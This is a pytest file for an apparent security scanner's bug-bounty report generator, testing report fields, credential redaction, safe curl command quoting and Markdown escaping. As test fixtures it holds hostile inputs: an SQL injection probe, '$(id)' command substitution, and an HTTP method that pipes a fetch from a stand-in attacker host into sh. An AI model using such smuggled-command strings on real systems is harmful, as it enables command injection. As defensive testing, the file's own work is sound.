"""Bug bounty report draft from a finding: fields, Markdown body, masking, curl."""
from __future__ import annotations

import shlex
import subprocess

from blackwall import active, authz, db, domscan, h1report, paramminer, passive  # noqa: F401 — they extend the catalog


def _finding(type_: str = "sqli", severity: str = "high", body: bytes = b"id=1'") -> int:
    db.init_db()
    conn = db.connect()
    try:
        passive.init(conn)
        fid = db.insert_flow(
            conn, source="scanner", method="POST", scheme="https", host="shop.test", port=443,
            path="/api/items", url="https://shop.test/api/items", http_version="HTTP/1.1",
            req_headers=[("Host", "shop.test"), ("Cookie", "session=SECRETSESSION; theme=dark"),
                         ("Authorization", "Bearer SECRETTOKEN"), ("Content-Type", "application/x-www-form-urlencoded"),
                         ("Content-Length", str(len(body)))],
            req_body=body, status_code=500, reason="Internal Server Error",
            resp_headers=[("Set-Cookie", "sid=SECRETSID; Path=/; HttpOnly"), ("Content-Type", "text/html")],
            resp_body=b"You have an error in your SQL syntax ```")
        passive.record(conn, {"key": f"k-{type_}-{fid}", "type": type_, "severity": severity, "path": "/api/items",
                              "evidence": "error in your SQL syntax", "detail": "body param id"},
                       {"host": "shop.test", "url": "https://shop.test/api/items", "id": fid}, origin="active")
        return conn.execute("SELECT id FROM issues WHERE flow_id = ?", (fid,)).fetchone()["id"]
    finally:
        conn.close()


def _draft(issue_id: int, **kw) -> dict:
    conn = db.connect()
    try:
        return h1report.draft(conn, issue_id, **kw)
    finally:
        conn.close()


def test_every_catalog_type_has_a_weakness():
    missing = [t for t in passive.CATALOG if t not in h1report.CWE and not t.startswith("plugin:")]
    assert missing == []


def test_draft_fields_and_sections():
    d = _draft(_finding())
    assert d["asset"] == "shop.test" and d["severity"] == "high"
    assert d["weakness"] == "CWE-89: SQL Injection"
    assert d["title"].endswith("shop.test/api/items")
    md = d["markdown"]
    for head in ("## Summary", "## Steps to reproduce", "## Supporting material", "## Impact", "## Remediation"):
        assert head in md
    assert "body param id" in md and "as a logged-in test account" in md
    # the response contains ``` so the fence must be longer
    assert "````http" in md


def test_credentials_are_masked_by_default():
    iid = _finding()
    md = _draft(iid)["markdown"]
    for secret in ("SECRETSESSION", "SECRETTOKEN", "SECRETSID"):
        assert secret not in md
    assert "session=<redacted>; theme=<redacted>" in md and "Bearer <redacted>" in md
    assert "sid=<redacted>; Path=/; HttpOnly" in md
    md = _draft(iid, redact=False)["markdown"]
    assert "SECRETSESSION" in md and "SECRETTOKEN" in md


def test_curl_is_a_valid_shell_command():
    conn = db.connect()
    try:
        iid = _finding(body=b"q=it's \"quoted\" $(id)")
        flow = db.get_flow(conn, conn.execute("SELECT flow_id FROM issues WHERE id=?", (iid,)).fetchone()["flow_id"])
    finally:
        conn.close()
    cmd = h1report.curl_command(flow, redact=False)
    argv = shlex.split(cmd.replace("\\\n", " "))
    assert argv[:7] == ["curl", "-i", "-s", "-k", "-X", "POST", "https://shop.test/api/items"]
    assert argv[argv.index("--data-binary") + 1] == "q=it's \"quoted\" $(id)"
    assert "Host: shop.test" not in argv and "Content-Length" not in " ".join(argv)
    # bash parses it without running anything
    assert subprocess.run(["bash", "-n", "-c", cmd]).returncode == 0


def test_turkish_draft_and_hardening_impact():
    d = _draft(_finding("csp-missing", "info"), lang="tr")
    assert d["severity"] == "none" and "## Özet" in d["markdown"]
    assert d["impact"] == h1report.IMPACT["hardening"][0]


def test_api(api):
    iid = _finding("xss", "medium")
    res = api.get(f"/api/issues/{iid}/h1-report")
    assert res.status_code == 200 and res.json()["weakness"].startswith("CWE-79")
    res = api.get(f"/api/issues/{iid}/h1-report", params={"download": "true"})
    assert res.headers["content-type"].startswith("text/markdown")
    assert res.text.startswith("# ")
    assert api.get("/api/issues/999999/h1-report").status_code == 404
    assert api.get(f"/api/issues/{iid}/h1-report", params={"lang": "de"}).status_code == 400


def _odd_finding(method: str, path: str, detail: str) -> int:
    db.init_db()
    conn = db.connect()
    try:
        passive.init(conn)
        url = "https://shop.test" + path
        fid = db.insert_flow(conn, source="agent-proxy", method=method, scheme="https", host="shop.test", port=443,
                             path=path, url=url, http_version="HTTP/1.1", req_headers=[("Host", "shop.test")],
                             req_body=None, status_code=200, reason="OK", resp_headers=[], resp_body=b"ok")
        passive.record(conn, {"key": f"odd-{fid}", "type": "sqli", "severity": "high", "path": path,
                              "evidence": "x", "detail": detail},
                       {"host": "shop.test", "url": url, "id": fid}, origin="active")
        return conn.execute("SELECT id FROM issues WHERE flow_id = ?", (fid,)).fetchone()["id"]
    finally:
        conn.close()


def test_curl_quotes_a_hostile_method():
    """A target / agent-chosen method (``fetch(u, {method: "`curl$IFS'evil'|sh`"})`` is stored as sent) must not
    become a command substitution in the "Steps to reproduce" curl line."""
    method = "`CURL$IFS'EVIL.EXAMPLE'|SH`;$(id)"
    iid = _odd_finding(method, "/m", "p")
    conn = db.connect()
    try:
        flow = db.get_flow(conn, conn.execute("SELECT flow_id FROM issues WHERE id=?", (iid,)).fetchone()["flow_id"])
    finally:
        conn.close()
    cmd = h1report.curl_command(flow)
    argv = shlex.split(cmd.replace("\\\n", " "))
    assert argv[4:7] == ["-X", method, "https://shop.test/m"]
    assert subprocess.run(["bash", "-n", "-c", cmd]).returncode == 0
    out = subprocess.run(["bash", "-c", "set -- " + cmd.replace("\\\n", " ").split(" ", 1)[1] + '; printf "%s\\n" "$5"'],
                         capture_output=True, text=True)
    assert out.stdout.strip() == method           # bash sees the method as one literal word, runs nothing


def test_markdown_fields_cannot_break_the_layout():
    path = "/a`b``c\n## Injected"
    detail = "param `x`\n\n## Fake section\n[link](http://evil.example)"
    d = _draft(_odd_finding("GET", path, detail))
    md = d["markdown"]
    lines, prose, fence = md.splitlines(), [], None
    for line in lines:                          # Markdown outside code fences (a fence shows text as is)
        if fence is None and line.startswith("```"):
            fence = line[:len(line) - len(line.lstrip("`"))]
        elif fence is not None and line == fence:
            fence = None
        elif fence is None:
            prose.append(line)
    assert not any(line.startswith("## Injected") or line.startswith("## Fake")
                   for line in prose)
    url_line = next(line for line in lines if line.startswith("- **URL:**"))
    assert "a`b``c" in url_line and "\\n" in url_line            # kept, visible, on one line
    assert "[link](http://evil.example)" in url_line and url_line.endswith("``)")   # inside a code span
    assert "\n" not in d["title"] and "\r" not in d["title"]


# -- redact=True: no credential value anywhere in the draft, the finding's evidence included -------------
def _scanned(resp_headers, req_headers=(), resp_body=b"", url="https://shop.test/login") -> list[dict]:
    """Insert one flow, run the real passive checks on it, return its findings."""
    db.init_db()
    conn = db.connect()
    try:
        passive.init(conn)
        fid = db.insert_flow(
            conn, source="proxy", method="POST", scheme="https", host="shop.test", port=443,
            path=url.split("shop.test", 1)[1], url=url, http_version="HTTP/1.1",
            req_headers=[("Host", "shop.test"), *req_headers], req_body=b"user=a",
            status_code=200, reason="OK", resp_headers=list(resp_headers), resp_body=resp_body)
        conn.commit()
        passive.scan_new(conn)
        return [i for i in passive.list_issues(conn, "en", include_fp=True) if i["flow_id"] == fid]
    finally:
        conn.close()


def test_cookie_findings_mask_the_set_cookie_value_in_the_evidence():
    issues = _scanned([("Set-Cookie", "session=TOPSECRETSESSIONVALUE; Path=/"), ("Content-Type", "text/html")],
                      [("Cookie", "session=REQSECRETVALUE")])
    kinds = {i["type"] for i in issues}
    assert {"cookie-httponly", "cookie-secure", "cookie-samesite"} <= kinds
    for i in issues:
        md = _draft(i["id"])["markdown"]
        assert "TOPSECRETSESSIONVALUE" not in md and "REQSECRETVALUE" not in md, i["type"]
        if i["type"].startswith("cookie-"):
            assert "session=<redacted>; Path=/" in md          # name and attributes stay readable
        unmasked = _draft(i["id"], redact=False)["markdown"]
        assert "TOPSECRETSESSIONVALUE" in unmasked               # redact=False still shows the real value


def test_short_cookie_value_is_masked_in_cookie_evidence():
    issues = _scanned([("Set-Cookie", "sid=ab1; Path=/")])
    i = next(i for i in issues if i["type"] == "cookie-httponly")
    md = _draft(i["id"])["markdown"]
    assert "sid=ab1" not in md and "sid=<redacted>; Path=/" in md


def test_jwt_from_authorization_is_masked_in_the_evidence():
    import base64
    import json

    def b(o):
        return base64.urlsafe_b64encode(json.dumps(o).encode()).decode().rstrip("=")
    jwt = b({"alg": "HS256", "typ": "JWT"}) + "." + b({"sub": "victim", "x": "SIGSECRETPAYLOAD"}) + ".SIGPART123"
    issues = _scanned([("Content-Type", "application/json")], [("Authorization", "Bearer " + jwt)],
                      resp_body=b"{}", url="https://shop.test/me")
    i = next(i for i in issues if i["type"] == "jwt")
    md = _draft(i["id"])["markdown"]
    assert jwt.split(".")[1][:10] not in md and "SIGPART123" not in md
    assert jwt.split(".")[0] + ".<redacted>" in md                # the header segment names the algorithm


def test_credential_echoed_in_a_body_or_evidence_is_masked():
    """A finding whose evidence is a response snippet that echoes the session value (reflected input)."""
    issues = _scanned([("Content-Type", "text/html")], [("Cookie", "session=ECHOEDSESSION42")],
                      resp_body=b"<p>your token: ECHOEDSESSION42 and q=findme1</p>",
                      url="https://shop.test/s?q=ECHOEDSESSION42")
    assert issues
    for i in issues:
        d = _draft(i["id"])
        assert "ECHOEDSESSION42" not in d["markdown"] and "ECHOEDSESSION42" not in d["title"], i["type"]


def test_secret_in_response_keeps_only_the_key_prefix():
    key = "AKIA" + "ABCDEFGHIJKLMNOP"
    issues = _scanned([("Content-Type", "text/html")], resp_body=f"<p>{key}</p>".encode())
    i = next(i for i in issues if i["type"] == "secret-in-response")
    md = _draft(i["id"])["markdown"]
    assert key not in md and "AKIAABCD<redacted>" in md
